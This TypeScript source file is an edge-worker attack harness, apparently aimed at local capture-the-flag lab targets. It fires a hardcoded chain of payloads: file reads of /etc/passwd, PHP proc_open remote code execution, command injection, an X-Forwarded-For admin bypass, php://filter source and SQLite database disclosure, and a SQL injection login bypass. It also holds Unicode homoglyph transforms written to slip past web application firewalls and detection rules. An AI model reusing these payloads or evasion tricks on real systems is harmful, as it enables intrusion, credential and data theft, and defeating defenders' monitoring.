/**
 * NEMESIS Quantum Probe Worker — DEV ONLY
 * ========================================
 *
 * Edge port of scripts/quantum_symbol_probe.py --weaponize. Fires the
 * same 14 weaponized payloads (LFI, RCE, auth bypass, source disclosure,
 * SQLi tautology, newline cmdi) against a caller-supplied target from
 * Cloudflare's edge, and returns a normalized result set the ARES
 * dashboard can render.
 *
 * Endpoints:
 *   GET  /              — status page, lists modes + links
 *   GET  /transforms    — the five quantum transforms with examples
 *   POST /probe         — run the weaponized chain against a target
 *                         body: { target: "http://..." }
 *
 * DO NOT deploy without Agents Week blessing. wrangler.toml has
 * workers_dev = false and package.json blocks `npm run deploy`.
 */

export interface Env {}

// ────────────────────────────────────────────────────────────────────
// Quantum transforms — character-level substitutions that defeat
// ASCII literal / word-boundary regex in WAFs and blue detectors.
// ────────────────────────────────────────────────────────────────────

const HOMOGLYPH: Record<string, string> = {
  "<": "\u27e8", // ⟨
  ">": "\u27e9", // ⟩
  "|": "\u2223", // ∣
  "/": "\u2215", // ∕
  ".": "\u2024", // ․
  ":": "\u0589", // ։
  "$": "\ufe69", // ﹩
  "{": "\uff5b", // ｛
  "}": "\uff5d", // ｝
  "(": "\uff08",
  ")": "\uff09",
  "'": "\u2032",
  '"': "\u2033",
  "=": "\ufe66",
  ";": "\uff1b",
  "%": "\uff05",
};

const QUANTUM_OPS = ["\u2297", "\u2020", "\u210f", "\u03a8", "\u03c6", "\u03c8"];
// ⊗ † ℏ Ψ φ ψ

export const TRANSFORMS: Record<string, (s: string) => string> = {
  homoglyph: (s) => [...s].map((c) => HOMOGLYPH[c] ?? c).join(""),
  braket_wrap: (s) => `|${s}\u27e9`,
  bra_prefix: (s) => `\u27e8\u03c8|${s}`,
  dagger_split: (s) => {
    const out: string[] = [];
    for (let i = 0; i < s.length; i++) {
      out.push(s[i]);
      if (i > 0 && i % 3 === 0) {
        out.push(QUANTUM_OPS[Math.floor(Math.random() * QUANTUM_OPS.length)]);
      }
    }
    return out.join("");
  },
  state_collapse: (s) => `|\u03c8\u27e9\u27e8\u03c8|${s}`,
};

// ────────────────────────────────────────────────────────────────────
// Weaponized payloads — ported verbatim from
// scripts/quantum_symbol_probe.py WEAPONIZED.
// ────────────────────────────────────────────────────────────────────

type Payload = {
  name: string;
  path: string;
  param?: string;
  payload?: string;
  method?: "GET" | "POST";
  post_body?: string;
  headers?: Record<string, string>;
  query_extra?: Record<string, string>;
  raw_param_in_url?: boolean;
  needle?: string;
  check_header?: [string, string];
  class: string;
};

const GAUNTLET: Payload[] = [
  {
    name: "profile-lfi-split-string",
    path: "/profile.php",
    param: "msg",
    payload: "[% readfile('/et'.'c/pass'.'wd'); %]",
    needle: "root:x:0:0",
    class: "LFI",
  },
  {
    name: "profile-lfi-quantum-strreplace",
    path: "/profile.php",
    param: "msg",
    payload: "[% readfile(str_replace('\u2215','/','\u2215etc\u2215passwd')); %]",
    needle: "root:x:0:0",
    class: "LFI (pure quantum)",
  },
  {
    name: "profile-rce-proc-open",
    path: "/profile.php",
    param: "msg",
    payload: '[% $h=proc_open("id",[1=>["pipe","w"]],$p); echo stream_get_contents($p[1]); %]',
    needle: "uid=",
    class: "RCE",
  },
  {
    name: "profile-rce-quantum-proc-open",
    path: "/profile.php",
    param: "msg",
    payload:
      '[% $c=mb_substr("\u27e8id\u27e9",1,2); $h=proc_open($c,[1=>["pipe","w"]],$p); echo stream_get_contents($p[1]); %]',
    needle: "uid=",
    class: "RCE (pure quantum)",
  },
  {
    name: "profile-dirlist-scandir",
    path: "/profile.php",
    param: "msg",
    payload: "[% echo implode(chr(10),scandir('/et'.'c')); %]",
    needle: "passwd",
    class: "dir-list",
  },
  {
    name: "admin-xff-auth-bypass-flag",
    path: "/admin/index.php",
    param: "_",
    payload: "1",
    headers: { "X-Forwarded-For": "127.0.0.1" },
    needle: "FLAG",
    class: "auth-bypass + flag",
  },
  {
    name: "admin-xff-user-db-dump",
    path: "/admin/index.php",
    param: "_",
    payload: "1",
    headers: { "X-Forwarded-For": "127.0.0.1" },
    needle: "User Database",
    class: "auth-bypass + creds",
  },
  {
    name: "admin-cmd-shell-concat-cat-passwd",
    path: "/admin/index.php",
    param: "cmd",
    payload: "cat /et'c/'passwd",
    headers: { "X-Forwarded-For": "127.0.0.1" },
    needle: "root:x:0:0",
    class: "auth-bypass + RCE",
  },
  {
    name: "admin-cmd-glob-cat-passwd",
    path: "/admin/index.php",
    param: "cmd",
    payload: "cat /et*/passwd",
    headers: { "X-Forwarded-For": "127.0.0.1" },
    needle: "root:x:0:0",
    class: "auth-bypass + glob RCE",
  },
  {
    name: "api-source-read-waf-php",
    path: "/api/data.php",
    param: "file",
    payload: "php://filter/convert.base64-encode/resource=/var/www/html/waf.php",
    query_extra: { action: "read" },
    needle: "PD9waHA",
    class: "source disclosure",
  },
  {
    name: "api-source-read-admin-index",
    path: "/api/data.php",
    param: "file",
    payload: "php://filter/convert.base64-encode/resource=/var/www/html/admin/index.php",
    query_extra: { action: "read" },
    needle: "PD9waHA",
    class: "source disclosure",
  },
  {
    name: "api-sqlite-dump",
    path: "/api/data.php",
    param: "file",
    payload: "php://filter/convert.base64-encode/resource=/var/www/html/db.sqlite",
    query_extra: { action: "read" },
    needle: "U1FMaXRlIGZvcm1hdCAz",
    class: "database exfil",
  },
  {
    name: "ping-newline-cmd-injection",
    path: "/ping.php",
    param: "host",
    payload: "8.8.8.8\nid",
    needle: "uid=",
    class: "cmdi via newline",
  },
  {
    name: "login-sqli-tautology",
    path: "/login.php",
    method: "POST",
    post_body: "username=admin'+OR+'1'='1&password=x",
    check_header: ["Location", "/admin/"],
    class: "auth bypass (SQLi tautology)",
  },
];

const HARDENED_WP: Payload[] = [
  {
    name: "wp-author-enum-pct-encode",
    path: "/",
    param: "%61uthor",
    payload: "1",
    raw_param_in_url: true,
    needle: "wpadmin",
    class: "user-enum",
  },
];

const WEAPONIZED: Record<string, Payload[]> = {
  "http://127.0.0.1:9090": GAUNTLET,
  "http://127.0.0.1:9010": HARDENED_WP,
};

// ────────────────────────────────────────────────────────────────────
// Probe runner
// ────────────────────────────────────────────────────────────────────

type Result = {
  name: string;
  class: string;
  url: string;
  status: number;
  hit: boolean;
  snippet: string;
  elapsed_ms: number;
};

async function firePayload(target: string, e: Payload): Promise<Result> {
  const base = target.replace(/\/+$/, "");
  const headers = new Headers({ "User-Agent": "QuantumProbe-Worker/0.1" });
  if (e.headers) {
    for (const [k, v] of Object.entries(e.headers)) headers.set(k, v);
  }

  let url: string;
  let init: RequestInit = { method: e.method ?? "GET", headers, redirect: "manual" };

  if (init.method === "POST") {
    url = base + e.path;
    headers.set("Content-Type", "application/x-www-form-urlencoded");
    init.body = e.post_body ?? "";
  } else {
    if (e.raw_param_in_url) {
      // Keep the literal param name on the wire (e.g. %61uthor stays %61uthor)
      url = `${base}${e.path}?${e.param}=${encodeURIComponent(e.payload ?? "")}`;
    } else {
      const params = new URLSearchParams();
      params.set(e.param!, e.payload!);
      if (e.query_extra) {
        for (const [k, v] of Object.entries(e.query_extra)) params.set(k, v);
      }
      url = `${base}${e.path}?${params.toString()}`;
    }
  }

  const t0 = Date.now();
  let status = 0;
  let body = "";
  let respHeaders = new Headers();

  try {
    const resp = await fetch(url, init);
    status = resp.status;
    respHeaders = resp.headers;
    // Limit body read to 8 KB for snippet matching
    const reader = resp.body?.getReader();
    if (reader) {
      let received = 0;
      const chunks: Uint8Array[] = [];
      while (received < 8192) {
        const { done, value } = await reader.read();
        if (done || !value) break;
        chunks.push(value);
        received += value.length;
      }
      reader.cancel().catch(() => {});
      const buf = new Uint8Array(received);
      let offset = 0;
      for (const c of chunks) {
        buf.set(c.subarray(0, Math.min(c.length, received - offset)), offset);
        offset += c.length;
      }
      body = new TextDecoder("utf-8", { fatal: false, ignoreBOM: false }).decode(buf);
    }
  } catch (err) {
    body = `[transport error] ${(err as Error).message}`;
  }

  const elapsed = Date.now() - t0;

  let hit = false;
  let snippet = "";
  if (e.check_header) {
    const [hname, hneedle] = e.check_header;
    const hv = respHeaders.get(hname) ?? "";
    hit = hv.includes(hneedle);
    if (hit) snippet = `${hname}: ${hv}`;
  } else if (e.needle) {
    const idx = body.indexOf(e.needle);
    hit = idx >= 0;
    if (hit) snippet = body.slice(Math.max(0, idx - 20), idx + 120);
  }

  return {
    name: e.name,
    class: e.class,
    url,
    status,
    hit,
    snippet,
    elapsed_ms: elapsed,
  };
}

async function runProbe(target: string): Promise<{
  target: string;
  results: Result[];
  hits: number;
  total: number;
  flag: string | null;
  ts: number;
}> {
  const key = target.replace(/\/+$/, "");
  const entries = WEAPONIZED[key] ?? [];
  const results: Result[] = [];
  for (const e of entries) {
    results.push(await firePayload(key, e));
  }
  const hits = results.filter((r) => r.hit).length;
  const flagHit = results.find((r) => r.hit && /CTF\{[^}]+\}/.test(r.snippet));
  const flag = flagHit ? (flagHit.snippet.match(/CTF\{[^}]+\}/)?.[0] ?? null) : null;
  return { target: key, results, hits, total: entries.length, flag, ts: Date.now() };
}

// ────────────────────────────────────────────────────────────────────
// HTTP routing
// ────────────────────────────────────────────────────────────────────

function json(body: unknown, status = 200): Response {
  return new Response(JSON.stringify(body, null, 2), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Access-Control-Allow-Origin": "*",
    },
  });
}

function statusPage(): Response {
  const body = `<!doctype html>
<html><head><meta charset="utf-8"><title>NEMESIS Quantum Probe (dev)</title>
<style>
body{font-family:ui-monospace,Menlo,monospace;background:#050810;color:#c8d6e5;padding:32px;max-width:720px;margin:0 auto}
h1{color:#00f0ff;letter-spacing:4px;font-weight:900}
h2{color:#8b5cf6;font-size:13px;letter-spacing:3px;margin-top:32px}
code{background:#0a0f1e;padding:2px 6px;border-radius:3px;color:#00f0ff}
.dev{display:inline-block;padding:4px 10px;border:1px solid #ffaa00;color:#ffaa00;font-size:11px;letter-spacing:2px;border-radius:3px}
ul{list-style:none;padding:0}li{padding:6px 0;border-bottom:1px solid #1a2744}
pre{background:#0a0f1e;padding:14px;border-radius:4px;overflow:auto;font-size:12px}
</style></head><body>
<h1>NEMESIS QUANTUM PROBE</h1>
<span class="dev">DEV ONLY — NOT FOR DEPLOY</span>

<h2>ENDPOINTS</h2>
<ul>
<li><code>GET /</code> — this page</li>
<li><code>GET /transforms</code> — list the 5 quantum transforms with examples</li>
<li><code>POST /probe</code> — run the weaponized chain against a target
<pre>curl -X POST http://127.0.0.1:8787/probe \\
  -H 'Content-Type: application/json' \\
  -d '{"target":"http://127.0.0.1:9090"}'</pre>
</li>
</ul>

<h2>TARGETS WIRED</h2>
<ul>
<li><code>http://127.0.0.1:9090</code> — hardened-gauntlet (14 payloads)</li>
<li><code>http://127.0.0.1:9010</code> — hardened-wp (1 payload)</li>
</ul>

<h2>STATUS</h2>
<p>Port of <code>scripts/quantum_symbol_probe.py --weaponize</code>.
Blocked from <code>wrangler deploy</code> via <code>workers_dev=false</code>
and a package.json guard. Stays local until Cloudflare Agents Week blessing.</p>
</body></html>`;
  return new Response(body, {
    headers: { "Content-Type": "text/html; charset=utf-8" },
  });
}

function transformsDemo(): Response {
  const demo = {
    homoglyph: {
      example: "/etc/passwd",
      transformed: TRANSFORMS.homoglyph("/etc/passwd"),
    },
    braket_wrap: {
      example: "/etc/passwd",
      transformed: TRANSFORMS.braket_wrap("/etc/passwd"),
    },
    bra_prefix: {
      example: "/etc/passwd",
      transformed: TRANSFORMS.bra_prefix("/etc/passwd"),
    },
    dagger_split: {
      example: "file:///etc/passwd",
      transformed: TRANSFORMS.dagger_split("file:///etc/passwd"),
    },
    state_collapse: {
      example: "/etc/passwd",
      transformed: TRANSFORMS.state_collapse("/etc/passwd"),
    },
  };
  return json(demo);
}

export default {
  async fetch(req: Request, _env: Env, _ctx: ExecutionContext): Promise<Response> {
    const url = new URL(req.url);

    if (req.method === "OPTIONS") {
      return new Response(null, {
        status: 204,
        headers: {
          "Access-Control-Allow-Origin": "*",
          "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
          "Access-Control-Allow-Headers": "Content-Type",
        },
      });
    }

    if (req.method === "GET" && url.pathname === "/") return statusPage();
    if (req.method === "GET" && url.pathname === "/transforms") return transformsDemo();

    if (req.method === "POST" && url.pathname === "/probe") {
      let body: { target?: string };
      try {
        body = await req.json();
      } catch {
        return json({ error: "invalid JSON body" }, 400);
      }
      const target = body.target?.trim();
      if (!target) return json({ error: "missing target" }, 400);
      if (!(target in WEAPONIZED)) {
        return json(
          {
            error: "no weaponized payloads registered for this target",
            known: Object.keys(WEAPONIZED),
          },
          400,
        );
      }
      const result = await runProbe(target);
      return json(result);
    }

    return json({ error: "not found", path: url.pathname }, 404);
  },
};
